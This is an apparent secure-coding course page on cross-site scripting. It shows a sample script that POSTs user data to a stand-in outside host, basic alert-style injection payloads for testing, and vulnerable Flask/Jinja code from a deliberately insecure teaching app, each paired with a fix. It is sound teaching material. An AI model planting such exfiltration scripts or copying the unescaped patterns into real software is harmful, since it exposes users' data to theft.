# Cross Site Scripting (XSS)

Cross-site scripting (XSS) attacks are a type of injection in which malicious scripts are injected into otherwise benign and trusted websites. XSS attacks occur when an attacker uses a web application to send malicious code, generally in the form of a browser-side script, to a different end user. Flaws that allow these attacks to succeed are quite widespread and occur anywhere a web application uses input from a user within the output it generates without validating or encoding it.

## Software Engineering Course Specifications

_"Cross-site scripting (XSS) involves injecting malicious code into an otherwise safe website. It is usually done through user input that is not sufficiently sanitised before being processed and stored on the server._  
_Students should be able to interpret fragments of JavaScript related to cross-site scripting."_

Either the malicious code was inserted into the code base because it was accidentally inserted without [code reviews](../security_testing_approaches/README.md#code-review) or an internal threat actor has intentionally inserted it, or an SQL/XSS code injection vulnerability has been exploited to insert it. Students should be able to identify that a script referring to a foreign context has been executed or that a POST request has been made to an unknown URL.

```html
<html>
  <head>
    <title>Welcome to yourWebsite</title>
    <link href="http://yourwebsite.com/favicon.png" />
  </head>
  <body>
    <h1>Your Website</h1>
    <script src="http://www.randomUrl.com/danger.js"></script>

    or

    <script>
      const response = fetch("http://www.randomUrl.com", {
        method: "POST",
        headers: {
          "Content-Type": "application/json; charset=UTF-8",
        },
        body: JSON.stringify(yourData),
      });
    </script>
  </body>
</html>
```

## How to penetrate test for this vulnerability

To use these scripts, paste them into any input boxes or after the URL in the browser address bar and see what gets executed or saved to the HTML.

- `<script>alert(1)</script>`
- `<img src=x onerror=alert(1)>`
- `<svg onload=alert(1)>`
- `<iframe src="javascript:alert(1)"></iframe>`

## How to countermeasure this vulnerability

1. Regular [code reviews](../security_testing_approaches/README.md#code-review)
2. Only known and secure third-party libraries should be externally linked. Preferably, after a code review, third-party libraries should be locally served.
3. Monitor 3rd party libraries for known vulnerabilities and, on discovery, patch the vulnerabilities.
4. Implement [Defensive data handling](../defensive_data_handling/README.md).
5. Declare the language `<html lang="en">`.
6. Declare charset `<meta charset="utf-8">`.
7. Implement a [Content Security Policy (CSP)](../content_security_policy/README.md) that blocks inline scripts and scripts from unknown websites.

## Unsecure and secure patterns

The unsecure code is copied directly from The Unsecure PWA. The secure code is one way to patch it.

### Pattern 1: Message from the URL shown without escaping (reflected XSS)

<table>
<tr>
<th align="left">❌ Unsecure</th>
<td>

[templates/index.html](../../templates/index.html), user message

```html
<div>{{ msg|safe }}</div>
```

</td>
</tr>
<tr>
<th align="left">✅ Secure</th>
<td>

[templates/index.html](../../templates/index.html)

```html
<div>{{ msg }}</div>
```

</td>
</tr>
<tr>
<th align="left">💡 Why it is better</th>
<td>

`msg` comes straight from the URL, and `|safe` tells Jinja2 to trust it. A link such as `/?msg=<img src=x onerror=alert(1)>` therefore runs a script on the real site. Without `|safe`, Jinja2 turns `<` into `&lt;`, so the browser displays the text and never runs it. Only use `|safe` on content that no user can influence.

</td>
</tr>
</table>

### Pattern 2: Feedback written straight into HTML (stored XSS)

<table>
<tr>
<th align="left">❌ Unsecure</th>
<td>

[user_management.py](../../user_management.py), `listFeedback()`

```python
def listFeedback():
    con = sql.connect("database_files/database.db")
    cur = con.cursor()
    data = cur.execute("SELECT * FROM feedback").fetchall()
    con.close()
    f = open("templates/partials/success_feedback.html", "w")
    for row in data:
        f.write("<p>\n")
        f.write(f"{row[1]}\n")
        f.write("</p>\n")
    f.close()
```

</td>
</tr>
<tr>
<th align="left">✅ Secure</th>
<td>

[user_management.py](../../user_management.py)

```python
def listFeedback():
    con = sql.connect("database_files/database.db")
    cur = con.cursor()
    data = cur.execute("SELECT feedback FROM feedback").fetchall()
    con.close()
    return data
```

[main.py](../../main.py), each time `success.html` is rendered

```python
return render_template(
    "/success.html",
    state=True,
    value="Back",
    feedback=dbHandler.listFeedback(),
)
```

[templates/success.html](../../templates/success.html), replacing the `include` line

```html
{% for row in feedback %}
<p>{{ row[0] }}</p>
{% endfor %}
```

</td>
</tr>
<tr>
<th align="left">💡 Why it is better</th>
<td>

The unsecure version builds HTML by hand, so a script submitted as feedback is saved and then runs for every user who views the page. The secure version passes the feedback to the template as data, and `{{ row[0] }}` escapes it automatically. The feedback is stored exactly as it was typed and made safe at the moment it is displayed.

</td>
</tr>
</table>

### Pattern 3: Script loaded from an unknown website

<table>
<tr>
<th align="left">❌ Unsecure</th>
<td>

[templates/layout.html](../../templates/layout.html), end of the page

```html
<script src="static/js/serviceWorker.js"></script>
<script src="static/js/app.js"></script>
<script src="https//getfreebootstrap.ru/bootstrap.js"></script>
```

</td>
</tr>
<tr>
<th align="left">✅ Secure</th>
<td>

[templates/layout.html](../../templates/layout.html)

```html
<script src="static/js/app.js"></script>
```

</td>
</tr>
<tr>
<th align="left">💡 Why it is better</th>
<td>

A script from another website runs with full access to your page, including anything typed into the login form. Nothing in the app uses this one, so delete it. A typing error (`https//` has no colon) currently stops it loading, but "fixing" the typing error would switch the attack on. If you need a library, review it and serve your own copy from `static/js/`. `serviceWorker.js` is removed here too, because `app.js` already registers it correctly.

</td>
</tr>
</table>
